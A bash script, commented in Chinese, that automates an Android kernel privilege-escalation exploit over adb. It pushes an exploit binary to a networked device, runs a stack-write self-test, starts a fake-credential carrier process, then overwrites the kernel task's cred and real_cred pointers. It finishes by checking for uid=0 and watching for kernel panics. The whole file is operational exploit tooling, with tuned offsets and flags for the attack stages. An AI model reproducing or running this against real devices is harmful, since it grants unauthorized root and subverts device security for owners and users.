#!/bin/bash
# 判据 B 端到端：A 自检 → B 起 fake cred 载体 → C 一次进程写 cred+real_cred → 看 [ids]
ADB="adb -s 192.168.31.142:5555"; BIN=/tmp/glf.d6      # 37e8f764
waitdev(){ for t in $(seq 1 40); do timeout 8 $ADB connect >/dev/null 2>&1
  U=$(timeout 8 $ADB shell 'cut -d. -f1 /proc/uptime' 2>/dev/null|tr -d '\r')
  [ -n "$U" ] && [ "$U" -gt 40 ] 2>/dev/null && { echo "[dev] up=${U}s"; return 0; }; sleep 8; done; return 1; }
alive(){ U=$(timeout 20 $ADB shell 'cut -d. -f1 /proc/uptime' 2>/dev/null|tr -d '\r'); echo "[uptime] ${U}s"; [ -n "$U" ] && [ "$U" -gt 40 ]; }
prep(){ timeout 90 $ADB push $BIN /data/local/tmp/glfZ >/dev/null 2>&1
  m=$(md5sum $BIN|cut -d' ' -f1); d=$(timeout 20 $ADB shell 'md5sum /data/local/tmp/glfZ 2>/dev/null'|cut -d' ' -f1|tr -d '\r')
  echo "[md5] $m vs $d"; [ "$m" = "$d" ] || return 1; }

waitdev || { echo "设备离线"; exit 1; }
prep || exit 1

echo; echo "=== A. CLEAN1 干净写自检（靶=栈内，期望设备存活）==="
timeout 150 $ADB shell 'cd /data/local/tmp && rm -f gl12.log; G12_CLEAN1=1 G12_R1ONLY=1 G12_R1_PC_SB=0x2ff8 G12_R1_RIGHT=0 G12_TASK_FROM_CUR=1 G12_WALK_SCHED=1 G12_SKIP_TRIGGER=1 timeout 45 ./glfZ root > oA.txt 2>&1; echo rc=$?; grep -aE "r1-single|walk-sched|skip-walk" gl12.log|tail -2' 2>&1|tail -4
alive || { echo "[A] panic ⇒ 停"; exit 1; }

echo; echo "=== B. 起 fake cred 载体（自控 cred + fake user_ns，无需读）==="
timeout 60 $ADB shell 'cd /data/local/tmp && rm -f gl_cred_addr oB.txt; (setsid nohup ./glfZ credstamp > oB.txt 2>&1 &); sleep 3; cat oB.txt; cat gl_cred_addr 2>/dev/null' 2>&1|tail -3
CRED=$(timeout 20 $ADB shell 'cat /data/local/tmp/gl_cred_addr 2>/dev/null'|awk '{print $1}'|tr -d '\r')
echo "[B] cred_addr=$CRED"; [ -n "$CRED" ] || { echo "[B] 载体失败 ⇒ 停"; exit 1; }

echo; echo "=== C. 一个进程内写 task->cred 与 task->real_cred ==="
timeout 200 $ADB shell 'cd /data/local/tmp && G12_SKIP_R1=1 G12_CLEAN1=1 G12_R2_PC_CUR=0x7f0 G12_R2_RIGHT_CRED=1 G12_R3_PC_CUR=0x7f0 G12_R3_RIGHT_CRED=1 G12_TASK_FROM_CUR=1 G12_WALK_SCHED=1 G12_SKIP_TRIGGER=1 timeout 90 ./glfZ rootd3 > oC.txt 2>&1; echo rc=$?; grep -aE "ids|after write|no root|r2-|r3-" oC.txt gl12.log 2>/dev/null|tail -6' 2>&1|tail -8
alive && echo "[C] 完成（若出现 uid=0 ⇒ 判据 B 达成）"
